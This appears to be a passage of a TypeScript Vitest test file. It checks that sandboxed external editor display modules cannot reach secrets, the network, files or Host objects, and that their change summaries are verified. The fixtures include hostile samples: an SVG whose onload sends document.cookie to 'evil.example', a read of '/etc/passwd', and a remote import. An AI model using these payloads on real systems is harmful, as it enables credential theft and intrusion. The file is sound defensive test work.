import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { contentHash } from '@editor-platform/artifact-core';
import { runIsolatedDisplay } from '@editor-platform/extension-runtime/display-isolation';
import {
  checkedExternalDiff,
  displayModule,
  externalDisplayProblems,
  isolatedKindDisplay,
  summarizeExternal,
  type ExternalDisplayDeclaration,
  type ExternalDisplayModule,
} from './isolated';
import { formatChangeSummary, inputHash, renderPreview, type PreviewKind } from './index';

/**
 * docs/deliverable-display-design.md, "外部 Editor を隔離する": test Editors that try to read
 * secrets, other content, the network and Host files, that exceed the limits and that return a
 * dangerous SVG, for each of preview, change summary and diff. Every attempt is refused for real
 * and the Host keeps working.
 */
const SECRET = 'oep-isolation-secret-9f1c';
const isDoc = (c: unknown) =>
  !!c && typeof c === 'object' && Array.isArray((c as { items?: unknown }).items);
const declaration: ExternalDisplayDeclaration = {
  family: 'document',
  units: [{ id: 'item', label: { ja: '項目', en: 'item' }, at: '/items' }],
};
const doc = { items: [{ id: 'a', title: 'First' }] };
const module = (source: string, exports: ExternalDisplayModule['exports'] = ['outline']) =>
  displayModule(source, exports);
const external = (source: string, exports?: ExternalDisplayModule['exports'], d = declaration) =>
  ({
    kind: 'ext.sample',
    validate: isDoc,
    display: isolatedKindDisplay(d, module(source, exports), { cpuMs: 500, wallMs: 5_000 }),
  }) satisfies PreviewKind;

beforeAll(() => {
  process.env.OEP_ISOLATION_SECRET = SECRET;
});
afterAll(() => {
  delete process.env.OEP_ISOLATION_SECRET;
});

describe('external display code runs isolated', () => {
  it('makes an outline from the content it is given', async () => {
    const kind = external(
      'export function outline(c, locale) { return c.items.map((i) => `${locale}:${i.title}`); }',
    );
    expect(await renderPreview(kind, doc)).toMatchObject({
      status: 'ready',
      format: 'outline',
      body: { lines: [{ text: 'ja:First' }] },
      contentHash: await contentHash(doc),
    });
  });

  it('sees no environment, network, files, Host objects or clocks', async () => {
    const probe = `
      export function outline() {
        const seen = [];
        const tryIt = (name, fn) => { try { seen.push(name + ':' + String(fn())); } catch (e) { seen.push(name + ':refused'); } };
        tryIt('process', () => typeof process);
        tryIt('env', () => globalThis.process && globalThis.process.env && globalThis.process.env.OEP_ISOLATION_SECRET);
        tryIt('fetch', () => typeof fetch);
        tryIt('xhr', () => typeof XMLHttpRequest);
        tryIt('websocket', () => typeof WebSocket);
        tryIt('require', () => typeof require);
        tryIt('std', () => typeof std + typeof os);
        tryIt('Function', () => typeof Function);
        tryIt('ctor', () => (function () {}).constructor('return 1')());
        tryIt('random', () => typeof Math.random);
        tryIt('setTimeout', () => typeof setTimeout);
        tryIt('globals', () => Object.getOwnPropertyNames(globalThis).filter((k) => !/^[A-Z]/.test(k) && !['globalThis','parseInt','parseFloat','isNaN','isFinite','decodeURI','decodeURIComponent','encodeURI','encodeURIComponent','escape','unescape','undefined','NaN','Infinity'].includes(k)).join(','));
        return seen;
      }`;
    const preview = await renderPreview(external(probe), doc);
    if (preview.status !== 'ready' || preview.format !== 'outline')
      throw new Error(JSON.stringify(preview));
    const lines = preview.body.lines.map((l) => l.text);
    expect(lines).toEqual([
      'process:undefined',
      'env:undefined',
      'fetch:undefined',
      'xhr:undefined',
      'websocket:undefined',
      'require:undefined',
      'std:undefinedundefined',
      'Function:undefined',
      'ctor:refused',
      'random:undefined',
      'setTimeout:undefined',
      'globals:',
    ]);
    expect(JSON.stringify(preview)).not.toContain(SECRET);
  });

  it('cannot import modules, files or URLs', async () => {
    for (const source of [
      "import fs from 'node:fs'; export function outline() { return [fs.readFileSync('/etc/passwd', 'utf8')]; }",
      "import * as os from 'os'; export function outline() { return [String(os)]; }",
      "import x from 'https://evil.example/x.js'; export function outline() { return [x]; }",
      "import x from './display'; export function outline() { return [x]; }",
    ])
      expect(await renderPreview(external(source), doc), source).toMatchObject({
        status: 'failed',
        reason: 'threw',
      });
    const dynamic = await renderPreview(
      external("export function outline() { import('node:fs'); return ['started']; }"),
      doc,
    );
    // A dynamic import can only start: it never resolves (no event loop, no loader for it).
    expect(dynamic).toMatchObject({ status: 'ready' });
    expect(JSON.stringify(dynamic)).not.toContain('passwd');
  });

  it('gets only the content and the declared inputs it is given', async () => {
    const kind = external(
      'export function image(c, inputs) { return `<svg xmlns="http://www.w3.org/2000/svg"><title>${Object.keys(inputs).join(",")}|${JSON.stringify(c)}</title></svg>`; }',
      ['image'],
      { ...declaration, preview: { capability: 'image', inputs: ['font'] } },
    );
    const preview = await renderPreview(kind, doc, {
      inputs: {
        font: { version: 'v1', hash: await inputHash('glyphs'), data: 'glyphs' },
        other: { version: 'v9', hash: 'b'.repeat(64), data: SECRET },
      },
    });
    expect(preview).toMatchObject({ status: 'ready', format: 'svg' });
    if (preview.status !== 'ready') throw new Error('not ready');
    expect(preview.body).toContain('font|');
    expect(preview.body).not.toContain(SECRET);
    expect(preview.body).not.toContain('other');
  });

  it('gives a binary input to image() as bytes', async () => {
    const kind = external(
      'export function image(c, inputs) { const d = inputs.font.data; return `<svg xmlns="http://www.w3.org/2000/svg"><title>${d instanceof Uint8Array}:${Array.from(d).join(",")}</title></svg>`; }',
      ['image'],
      { ...declaration, preview: { capability: 'image', inputs: ['font'] } },
    );
    const data = Uint8Array.from([0, 1, 2, 250, 251, 255, 64]);
    const preview = await renderPreview(kind, doc, {
      inputs: { font: { version: 'v1', hash: await inputHash(data), data } },
    });
    expect(preview).toMatchObject({ status: 'ready', format: 'svg' });
    if (preview.status !== 'ready') throw new Error('not ready');
    expect(preview.body).toContain('true:0,1,2,250,251,255,64');
  });

  it('stops a module at the time, memory, stack and output limits, and keeps the Host working', async () => {
    const cases: [string, string][] = [
      ['export function outline() { for (;;) {} }', 'time-limit'],
      ['export function outline() { return [new Array(2e6).fill(0).length]; }', 'memory-limit'],
      [
        'export function outline() { const f = (n) => f(n + 1) + 1; return [f(0)]; }',
        'memory-limit',
      ],
      ["export function outline() { return ['x'.repeat(2_000_000)]; }", 'output-too-large'],
      ["export function outline() { throw new Error('" + SECRET + "'); }", 'threw'],
      ['export function outline() { return Promise.resolve(["late"]); }', 'invalid-output'],
      ['export function other() { return []; }', 'missing-function'],
    ];
    for (const [source, reason] of cases) {
      const kind = {
        kind: 'ext.sample',
        validate: isDoc,
        display: isolatedKindDisplay(declaration, module(source), {
          cpuMs: 300,
          memoryBytes: 4 * 1024 * 1024,
          wallMs: 5_000,
        }),
      };
      const preview = await renderPreview(kind, doc);
      // A missing function is reported by the runtime as threw at the preview level.
      expect(preview, source).toMatchObject({
        status: 'failed',
        reason: reason === 'missing-function' ? 'threw' : reason,
      });
      expect(JSON.stringify(preview)).not.toContain(SECRET);
    }
    expect(
      await renderPreview(external('export function outline() { return ["after"]; }'), doc),
    ).toMatchObject({
      status: 'ready',
      body: { lines: [{ text: 'after' }] },
    });
  }, 60_000);

  it('kills a module at the wall clock and starts a fresh runtime after it', async () => {
    await runIsolatedDisplay('export function outline() { return []; }', 'outline', [{}]);
    const started = Date.now();
    const slow = await runIsolatedDisplay(
      'export function outline() { for (;;) {} }',
      'outline',
      [{}, 'ja'],
      { wallMs: 300 },
    );
    expect(slow).toEqual({ ok: false, reason: 'time-limit' });
    // Stopped by the wall clock, before the 2 s CPU limit.
    expect(Date.now() - started).toBeLessThan(1_500);
    expect(
      await runIsolatedDisplay('export function outline(c) { return [c.n]; }', 'outline', [
        { n: 1 },
        'ja',
      ]),
    ).toEqual({ ok: true, value: [1] });
  });

  it('stops a loop at the CPU limit inside the engine, before the wall clock', async () => {
    await runIsolatedDisplay('export function outline() { return []; }', 'outline', [{}]);
    const started = Date.now();
    expect(
      await runIsolatedDisplay('export function outline() { for (;;) {} }', 'outline', [{}], {
        cpuMs: 200,
      }),
    ).toEqual({ ok: false, reason: 'time-limit' });
    expect(Date.now() - started).toBeLessThan(5_000);
  });

  it('counts the input and output limits in UTF-8 bytes', async () => {
    const wide = 'あ'.repeat(400); // 400 characters, 1,200 bytes
    expect(
      await runIsolatedDisplay('export function outline(c) { return [c]; }', 'outline', [wide], {
        inputBytes: 1_000,
      }),
    ).toEqual({ ok: false, reason: 'invalid-input' });
    expect(
      await runIsolatedDisplay(
        "export function outline() { return ['あ'.repeat(400)]; }",
        'outline',
        [{}],
        { outputBytes: 1_000 },
      ),
    ).toEqual({ ok: false, reason: 'output-too-large' });
  });

  it('copies the arguments when the call is made', async () => {
    const content = { title: 'submitted' };
    const pending = runIsolatedDisplay(
      'export function outline(c) { return [c.title]; }',
      'outline',
      [content],
    );
    content.title = 'x'.repeat(5_000_000);
    expect(await pending).toEqual({ ok: true, value: ['submitted'] });
  });

  it('refuses a result that is not plain data', async () => {
    expect(
      await runIsolatedDisplay(
        'export function review() { return Promise.resolve({}); }',
        'review',
        [1, 2],
      ),
    ).toEqual({ ok: false, reason: 'invalid-output' });
  });

  it('cannot loosen the limits a Host sets, and refuses input it cannot copy', async () => {
    expect(
      await runIsolatedDisplay('export function outline() { for (;;) {} }', 'outline', [{}, 'ja'], {
        cpuMs: 1e9,
        wallMs: 1e9,
      }),
    ).toEqual({ ok: false, reason: 'time-limit' });
    const cyclic: Record<string, unknown> = {};
    cyclic.self = cyclic;
    expect(
      await runIsolatedDisplay('export function outline() { return []; }', 'outline', [cyclic]),
    ).toEqual({
      ok: false,
      reason: 'invalid-input',
    });
    expect(
      await runIsolatedDisplay('export function outline() { return []; }', 'outline', [{}], {
        sourceBytes: 10,
      }),
    ).toEqual({ ok: false, reason: 'invalid-input' });
    // A sparse array is not JSON: a value, not a throw.
    await expect(
      runIsolatedDisplay('export function outline() { return []; }', 'outline', [
        { items: new Array(2) },
      ]),
    ).resolves.toEqual({ ok: false, reason: 'invalid-input' });
  }, 30_000);

  it('sanitizes a dangerous SVG and fails one that cannot be made safe', async () => {
    const image = (svg: string) =>
      external(`export function image() { return ${JSON.stringify(svg)}; }`, ['image'], {
        ...declaration,
        preview: { capability: 'image' },
      });
    const cleaned = await renderPreview(
      image(
        `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://evil.example/?'+document.cookie)"><script>alert(1)</script><image href="https://evil.example/t.png"/><rect width="1" height="1"/></svg>`,
      ),
      doc,
    );
    expect(cleaned).toMatchObject({ status: 'ready', format: 'svg' });
    if (cleaned.status !== 'ready') throw new Error('not ready');
    expect(cleaned.body).not.toMatch(/evil|script|onload|image/);
    expect(
      await renderPreview(
        image('<!DOCTYPE x [<!ENTITY a "aaaa">]><svg xmlns="http://www.w3.org/2000/svg">&a;</svg>'),
        doc,
      ),
    ).toMatchObject({ status: 'failed', reason: 'unsafe-svg' });
  });
});

describe('external change summaries', () => {
  const before = { items: [{ id: 'a', title: 'First' }] };
  const after = {
    items: [
      { id: 'a', title: 'Renamed' },
      { id: 'b', title: 'Second' },
    ],
  };
  const kind = { kind: 'ext.sample', display: isolatedKindDisplay(declaration, module('', [])) };
  const review = (changes: string) =>
    module(`export function review() { return { changes: ${changes}, view: [], fallback: [] }; }`, [
      'review',
    ]);
  const honest =
    "[{ domain: 'ext', kind: 'text', elementId: 'a', elementLabel: 'Renamed', property: 'title' }, { domain: 'ext', kind: 'added', elementId: 'b', elementLabel: 'Second', property: '' }]";

  it("always counts OEP's own structural diff, and verifies the module's diff beside it", async () => {
    const result = await summarizeExternal(
      kind,
      module(
        `export function review(b, a) { return { changes: ${honest}, view: [], fallback: [], units: [{ unit: 'item', added: 99 }] }; }`,
        ['review'],
      ),
      before,
      after,
    );
    if (!result.ok) throw new Error(result.reason);
    expect(formatChangeSummary(result.summary)).toBe('1項目を追加・1項目を修正');
    expect(result.summary.basis).toBe('structure');
    expect(result.semantic).toMatchObject({ status: 'verified' });
    if (result.semantic?.status !== 'verified') throw new Error('not verified');
    expect(result.semantic.summary.basis).toBe('ext:ext.sample');
    expect(formatChangeSummary(result.semantic.summary)).toBe('1項目を追加・1項目を修正');
  });

  it('never trusts a diff that hides, partly hides or invents changes', async () => {
    const cases: [string, unknown, unknown, string][] = [
      ['[]', before, after, 'hides-changes'],
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]",
        before,
        after,
        'hides-changes',
      ],
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]",
        after,
        after,
        'invents-changes',
      ],
      [
        `[...${honest}, { domain: 'ext', kind: 'removed', elementId: 'ghost', property: '' }]`,
        before,
        after,
        'unknown-members',
      ],
    ];
    for (const [changes, b, a, reason] of cases) {
      const result = await summarizeExternal(kind, review(changes), b, a);
      if (!result.ok) throw new Error(result.reason);
      expect(result.semantic, changes).toMatchObject({ status: 'unverified', reason });
      // The summary a Host relies on is OEP's structural count either way.
      expect(formatChangeSummary(result.summary)).toBe(
        b === a ? '変更なし' : '1項目を追加・1項目を修正',
      );
    }
  });

  it('never trusts a diff whose changes are not what happened', async () => {
    const two = {
      items: [
        { id: 'a', title: 'First' },
        { id: 'b', title: 'Second' },
      ],
    };
    const edited = {
      items: [
        { id: 'a', title: 'Renamed' },
        { id: 'b', title: 'Second' },
      ],
    };
    const cases: [string, string][] = [
      // a was changed, not removed; b did not change, it was not added.
      [
        "[{ domain: 'ext', kind: 'removed', elementId: 'a', property: '' }, { domain: 'ext', kind: 'added', elementId: 'b', property: '' }]",
        'misreports-changes',
      ],
      // An honest change, beside an unchanged member reported as added.
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }, { domain: 'ext', kind: 'added', elementId: 'b', property: '' }]",
        'misreports-changes',
      ],
      // a changed, but the diff says an unchanged member changed instead.
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }, { domain: 'ext', kind: 'text', elementId: 'b', property: 'title' }]",
        'misreports-changes',
      ],
      // A made-up element, and a word of the content that is not an element.
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }, { domain: 'ext', kind: 'text', elementId: 'z9', property: 'title' }]",
        'unknown-members',
      ],
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }, { domain: 'ext', kind: 'text', elementId: 'items', property: 'title' }]",
        'unknown-members',
      ],
      // An order claim where nothing was reordered, standing in for a member's edit.
      ["[{ domain: 'ext', kind: 'order', elementId: 'a', property: '' }]", 'misreports-changes'],
      // A setting change (no element) where only a member changed.
      [
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }, { domain: 'ext', kind: 'property', elementId: '', property: 'theme' }]",
        'misreports-changes',
      ],
    ];
    for (const [changes, reason] of cases) {
      const result = await summarizeExternal(kind, review(changes), two, edited);
      if (!result.ok) throw new Error(result.reason);
      expect(result.semantic, changes).toMatchObject({ status: 'unverified', reason });
      expect(formatChangeSummary(result.summary)).toBe('1項目を修正');
    }
    const honest = await summarizeExternal(
      kind,
      review("[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]"),
      two,
      edited,
    );
    expect(honest).toMatchObject({ ok: true, semantic: { status: 'verified' } });
    const swapped = { items: [...two.items].reverse() };
    const reorder = await summarizeExternal(
      kind,
      review("[{ domain: 'ext', kind: 'order', elementId: '', property: 'items' }]"),
      two,
      swapped,
    );
    expect(reorder).toMatchObject({ ok: true, semantic: { status: 'verified' } });
  });

  it('needs an added or removed member reported as such, and counts a layout change as an edit', async () => {
    const added = await summarizeExternal(
      kind,
      review("[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]"),
      { items: [] },
      { items: [{ id: 'a', title: 'New' }] },
    );
    expect(added).toMatchObject({
      ok: true,
      semantic: { status: 'unverified', reason: 'misreports-changes' },
    });
    // Its fields may be listed beside the addition.
    const listed = await summarizeExternal(
      kind,
      review(
        "[{ domain: 'ext', kind: 'added', elementId: 'a', property: '' }, { domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]",
      ),
      { items: [] },
      { items: [{ id: 'a', title: 'New' }] },
    );
    expect(listed).toMatchObject({ ok: true, semantic: { status: 'verified' } });

    const graph = {
      kind: 'ext.graph',
      display: isolatedKindDisplay(
        {
          family: 'diagram',
          units: [
            { id: 'node', label: { ja: 'ノード', en: 'node' }, at: '/nodes' },
            {
              id: 'node-layout',
              label: { ja: 'ノードの配置', en: 'node layout' },
              at: '/presentation/nodes',
              sameMembersAs: 'node',
            },
          ],
        },
        module('', []),
      ),
    };
    const at = (x: number) => ({
      nodes: [{ id: 'n1', label: 'A' }],
      presentation: { nodes: { n1: { x, y: 0 } } },
    });
    const moved = await summarizeExternal(
      graph,
      review("[{ domain: 'ext', kind: 'move', elementId: 'n1', property: 'position' }]"),
      at(0),
      at(10),
    );
    expect(moved).toMatchObject({ ok: true, semantic: { status: 'verified' } });
  });

  it('counts a member moved to another parent as changed', async () => {
    const grouped = {
      kind: 'ext.groups',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [{ id: 'item', label: { ja: '項目', en: 'item' }, at: '/groups/*/items' }],
        },
        module('', []),
      ),
    };
    const item = { id: 'x', title: 'Same' };
    const b = {
      groups: [
        { id: 'g1', items: [item] },
        { id: 'g2', items: [] },
      ],
    };
    const a = {
      groups: [
        { id: 'g1', items: [] },
        { id: 'g2', items: [item] },
      ],
    };
    const honest = await summarizeExternal(
      grouped,
      review("[{ domain: 'ext', kind: 'move', elementId: 'x', property: 'group' }]"),
      b,
      a,
    );
    expect(honest).toMatchObject({ ok: true, semantic: { status: 'verified' } });
    const unnamed = await summarizeExternal(
      grouped,
      module(
        "export function review() { return { changes: [], view: [], fallback: [{ path: '/meta', reason: 'x' }] }; }",
        ['review'],
      ),
      b,
      a,
    );
    expect(unnamed).toMatchObject({
      ok: true,
      semantic: { status: 'unverified', reason: 'hides-changes' },
    });
  });

  it("matches members of a collection by its declared key in OEP's own count", async () => {
    const keyedKind = {
      kind: 'ext.keyed',
      display: isolatedKindDisplay(
        {
          family: 'data',
          units: [
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/items', memberKey: 'key' },
          ],
        },
        module('', []),
      ),
    };
    const A = { key: 'a', title: 'A' };
    const B = { key: 'b', title: 'B' };
    const X = { key: 'x', title: 'X' };
    const count = async (b: unknown, a: unknown) => {
      const r = await summarizeExternal(keyedKind, undefined, b, a);
      if (!r.ok) throw new Error(r.reason);
      return formatChangeSummary(r.summary);
    };
    expect(await count({ items: [A, B] }, { items: [X, A, B] })).toBe('1項目を追加');
    expect(await count({ items: [X, A, B] }, { items: [A, B] })).toBe('1項目を削除');
    expect(await count({ items: [A, B] }, { items: [A, X, B] })).toBe('1項目を追加');
    expect(await count({ items: [A, X, B] }, { items: [A, B] })).toBe('1項目を削除');
    expect(await count({ items: [A, B] }, { items: [A, B, X] })).toBe('1項目を追加');
    expect(await count({ items: [A, B] }, { items: [B, A] })).toBe('並びを変更');
    // The external module reporting only x's addition is verified, and agrees with the count.
    const honest = await summarizeExternal(
      keyedKind,
      review("[{ domain: 'ext', kind: 'added', elementId: 'x', property: '' }]"),
      { items: [A, B] },
      { items: [X, A, B] },
    );
    expect(honest).toMatchObject({ ok: true, semantic: { status: 'verified' } });
    // A member without its key, or two with the same key: no count at all, not a wrong one.
    for (const bad of [{ items: [A, { title: 'no key' }] }, { items: [A, { ...B, key: 'a' }] }])
      expect(await summarizeExternal(keyedKind, undefined, { items: [A, B] }, bad)).toEqual({
        ok: false,
        reason: 'unkeyed-members',
      });
  });

  it('names a parent by its declared key, so reordering parents does not move their children', async () => {
    const nested = {
      kind: 'ext.nested',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            {
              id: 'group',
              label: { ja: 'グループ', en: 'group' },
              at: '/groups',
              memberKey: 'key',
            },
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/groups/*/items' },
          ],
        },
        module('', []),
      ),
    };
    const g1 = { key: 'g1', items: [{ id: 'a', title: 'A' }] };
    const g2 = { key: 'g2', items: [{ id: 'b', title: 'B' }] };
    const result = await summarizeExternal(
      nested,
      review("[{ domain: 'ext', kind: 'order', elementId: '', property: 'groups' }]"),
      { groups: [g1, g2] },
      { groups: [g2, g1] },
    );
    if (!result.ok) throw new Error(result.reason);
    expect(formatChangeSummary(result.summary)).toBe('並びを変更');
    expect(result.semantic).toMatchObject({ status: 'verified' });
  });

  it('lets an order claim cover a parent that differs only in the order of its members', async () => {
    const nested = {
      kind: 'ext.nested-order',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            {
              id: 'group',
              label: { ja: 'グループ', en: 'group' },
              at: '/groups',
              memberKey: 'key',
            },
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/groups/*/items' },
          ],
        },
        module('', []),
      ),
    };
    const a = { id: 'a', title: 'A' };
    const b = { id: 'b', title: 'B' };
    const before = { groups: [{ key: 'g1', items: [a, b] }] };
    const reordered = { groups: [{ key: 'g1', items: [b, a] }] };
    const orderOf = "[{ domain: 'ext', kind: 'order', elementId: 'g1', property: 'items' }]";
    const result = await summarizeExternal(nested, review(orderOf), before, reordered);
    if (!result.ok) throw new Error(result.reason);
    expect(formatChangeSummary(result.summary)).toBe('並びを変更');
    expect(result.semantic).toMatchObject({ status: 'verified' });
    // The order claim does not cover an edit beside the reorder.
    const edited = { groups: [{ key: 'g1', title: 'new', items: [b, a] }] };
    const hidden = await summarizeExternal(nested, review(orderOf), before, edited);
    if (!hidden.ok) throw new Error(hidden.reason);
    expect(hidden.semantic).toMatchObject({ status: 'unverified', reason: 'hides-changes' });
    // Nor an edit of a member it holds.
    const inner = { groups: [{ key: 'g1', items: [b, { id: 'a', title: 'A2' }] }] };
    const hiddenInner = await summarizeExternal(nested, review(orderOf), before, inner);
    if (!hiddenInner.ok) throw new Error(hiddenInner.reason);
    expect(hiddenInner.semantic).toMatchObject({ status: 'unverified', reason: 'hides-changes' });
  });

  it('verifies an order claim only for an element the contents hold and a reorder involves', async () => {
    const keyed = {
      kind: 'ext.order-ids',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/items', memberKey: 'key' },
          ],
        },
        module('', []),
      ),
    };
    const a = { key: 'a', title: 'A' };
    const b = { key: 'b', title: 'B' };
    const claim = (id: string) =>
      review(`[{ domain: 'ext', kind: 'order', elementId: '${id}', property: 'items' }]`);
    const run = (id: string) =>
      summarizeExternal(keyed, claim(id), { items: [a, b] }, { items: [b, a] });
    // The whole document (no element) and a member of the reordered collection: verified.
    for (const id of ['', 'a']) {
      const ok = await run(id);
      if (!ok.ok) throw new Error(ok.reason);
      expect(ok.semantic).toMatchObject({ status: 'verified' });
    }
    // An ID in neither content.
    const ghost = await run('ghost');
    if (!ghost.ok) throw new Error(ghost.reason);
    expect(ghost.semantic).toMatchObject({ status: 'unverified', reason: 'unknown-members' });
    // An element that exists but no reorder involves.
    const other = await summarizeExternal(
      keyed,
      claim('meta'),
      { items: [a, b], meta: { id: 'meta' } },
      { items: [b, a], meta: { id: 'meta' } },
    );
    if (!other.ok) throw new Error(other.reason);
    expect(other.semantic).toMatchObject({ status: 'unverified', reason: 'misreports-changes' });
  });

  it('puts in key order only the arrays the structural diff matches by key', async () => {
    const keyed = {
      kind: 'ext.positional',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/items', memberKey: 'key' },
          ],
        },
        module('', []),
      ),
    };
    // `values` has no declared key: its members are compared by position, so reversing them is an
    // edit of the item, which an order claim (for the reordered `tags`) does not cover.
    const x = { key: 'x', v: 1 };
    const y = { key: 'y', v: 2 };
    const t1 = { id: 't1' };
    const t2 = { id: 't2' };
    const result = await summarizeExternal(
      keyed,
      review("[{ domain: 'ext', kind: 'order', elementId: 'i1', property: 'tags' }]"),
      { items: [{ key: 'i1', values: [x, y], tags: [t1, t2] }] },
      { items: [{ key: 'i1', values: [y, x], tags: [t2, t1] }] },
    );
    if (!result.ok) throw new Error(result.reason);
    expect(result.semantic).toMatchObject({ status: 'unverified', reason: 'hides-changes' });
  });

  it('reads structural paths through declared parent keys when it counts', async () => {
    const nested = {
      kind: 'ext.keyed-objects',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            {
              id: 'group',
              label: { ja: 'グループ', en: 'group' },
              at: '/groups',
              memberKey: 'key',
            },
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/groups/*/items' },
          ],
        },
        module('', []),
      ),
    };
    // Object members named `a` and `["a"]` stay two members.
    const result = await summarizeExternal(
      nested,
      undefined,
      { groups: [{ key: 'g1', items: { a: { t: 1 }, '["a"]': { t: 1 } } }] },
      { groups: [{ key: 'g1', items: { a: { t: 2 }, '["a"]': { t: 2 } } }] },
    );
    if (!result.ok) throw new Error(result.reason);
    expect(formatChangeSummary(result.summary)).toBe('2項目を修正');
  });

  it('checks the direction of a change to an element outside the declared collections', async () => {
    const bare = {
      kind: 'ext.bare',
      display: isolatedKindDisplay({ family: 'other' }, module('', [])),
    };
    const b = { items: [{ id: 'a', title: 'old' }] };
    const a = { items: [{ id: 'a', title: 'new' }] };
    const claim = (kind: string) =>
      summarizeExternal(
        bare,
        review(`[{ domain: 'ext', kind: '${kind}', elementId: 'a', property: 'title' }]`),
        b,
        a,
      );
    expect(await claim('removed')).toMatchObject({
      ok: true,
      semantic: { status: 'unverified', reason: 'misreports-changes' },
    });
    expect(await claim('added')).toMatchObject({
      ok: true,
      semantic: { status: 'unverified', reason: 'misreports-changes' },
    });
    expect(await claim('text')).toMatchObject({ ok: true, semantic: { status: 'verified' } });
  });

  it('does not verify a claim about an ID that names members of several collections', async () => {
    const twoUnits = {
      kind: 'ext.two',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/items' },
            { id: 'note', label: { ja: 'メモ', en: 'note' }, at: '/notes' },
          ],
        },
        module('', []),
      ),
    };
    const b = { items: [{ id: 'a', title: 'x' }], notes: [{ id: 'a', title: 'y' }] };
    const a = { items: [{ id: 'a', title: 'x2' }], notes: [{ id: 'a', title: 'y' }] };
    const result = await summarizeExternal(
      twoUnits,
      review("[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]"),
      b,
      a,
    );
    if (!result.ok) throw new Error(result.reason);
    expect(result.semantic).toMatchObject({ status: 'unverified', reason: 'ambiguous-members' });
    expect(formatChangeSummary(result.summary)).toBe('1項目を修正');
    // Also when those members did not change and the claim rides beside an honest one.
    const withC = { ...b, items: [...b.items, { id: 'c', title: 'z' }] };
    const editedC = { ...b, items: [...b.items, { id: 'c', title: 'z2' }] };
    const beside = await summarizeExternal(
      twoUnits,
      review(
        "[{ domain: 'ext', kind: 'text', elementId: 'c', property: 'title' }, { domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]",
      ),
      withC,
      editedC,
    );
    if (!beside.ok) throw new Error(beside.reason);
    expect(beside.semantic).toMatchObject({ status: 'unverified', reason: 'ambiguous-members' });
  });

  it("puts a budget on OEP's own count: too large or too deep is a value, not a throw or a stall", async () => {
    const big = { items: [{ id: 'a', title: 'x'.repeat(3_000_000) }] };
    expect(await summarizeExternal(kind, undefined, big, big)).toEqual({
      ok: false,
      reason: 'too-large',
    });
    expect(await summarizeExternal(kind, undefined, before, after, { inputBytes: 10 })).toEqual({
      ok: false,
      reason: 'too-large',
    });
    let deep: unknown = { id: 'leaf' };
    for (let i = 0; i < 1_000; i++) deep = { child: deep };
    expect(await summarizeExternal(kind, undefined, deep, { items: [] })).toEqual({
      ok: false,
      reason: 'too-large',
    });
  });

  it('refuses an empty diff for changed contents of a kind without units', async () => {
    const bare = {
      kind: 'ext.bare',
      display: isolatedKindDisplay({ family: 'other' }, module('', [])),
    };
    const result = await summarizeExternal(bare, review('[]'), before, after);
    if (!result.ok) throw new Error(result.reason);
    expect(result.semantic).toMatchObject({ status: 'unverified', reason: 'hides-changes' });
    expect(formatChangeSummary(result.summary)).not.toBe('変更なし');
  });

  it('allows a semantic diff to count differently from the structural one', async () => {
    // More changes than the structural diff counts (a split edit, fields beside an addition) are still verified.
    const grouped = await summarizeExternal(
      kind,
      review(
        "[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }, { domain: 'ext', kind: 'added', elementId: 'b', property: '' }, { domain: 'ext', kind: 'text', elementId: 'b', property: 'title' }, { domain: 'ext', kind: 'field', elementId: 'a', property: 'rank' }]",
      ),
      before,
      after,
    );
    if (!grouped.ok) throw new Error(grouped.reason);
    expect(grouped.semantic).toMatchObject({ status: 'verified' });
  });

  it('uses the shared structural diff alone when the module has no review', async () => {
    const result = await summarizeExternal(kind, undefined, before, after);
    if (!result.ok) throw new Error(result.reason);
    expect(formatChangeSummary(result.summary)).toBe('1項目を追加・1項目を修正');
    expect(result.semantic).toBeUndefined();
  });

  it("never runs a review adapter the caller's kind carries", async () => {
    let ran = false;
    const carrying = {
      ...kind,
      operations: {
        review: {
          domain: 'host',
          diff: () => {
            ran = true;
            return { changes: [], view: [], fallback: [] };
          },
        },
      },
    };
    const result = await summarizeExternal(carrying, undefined, before, after);
    if (!result.ok) throw new Error(result.reason);
    expect(ran).toBe(false);
    expect(result.summary.basis).toBe('structure');
    expect(formatChangeSummary(result.summary)).toBe('1項目を追加・1項目を修正');
  });

  it('knows members by their declared key when it verifies', async () => {
    const keyed = {
      kind: 'ext.keyed',
      display: isolatedKindDisplay(
        {
          family: 'document',
          units: [
            { id: 'item', label: { ja: '項目', en: 'item' }, at: '/items', memberKey: 'key' },
          ],
        },
        module('', []),
      ),
    };
    const result = await summarizeExternal(
      keyed,
      review("[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]"),
      { items: [{ key: 'a', title: 'First' }] },
      { items: [{ key: 'a', title: 'Renamed' }] },
    );
    if (!result.ok) throw new Error(result.reason);
    expect(result.semantic).toMatchObject({ status: 'verified' });
    // Naming one keyed member while another changed is still partial hiding.
    const partial = await summarizeExternal(
      keyed,
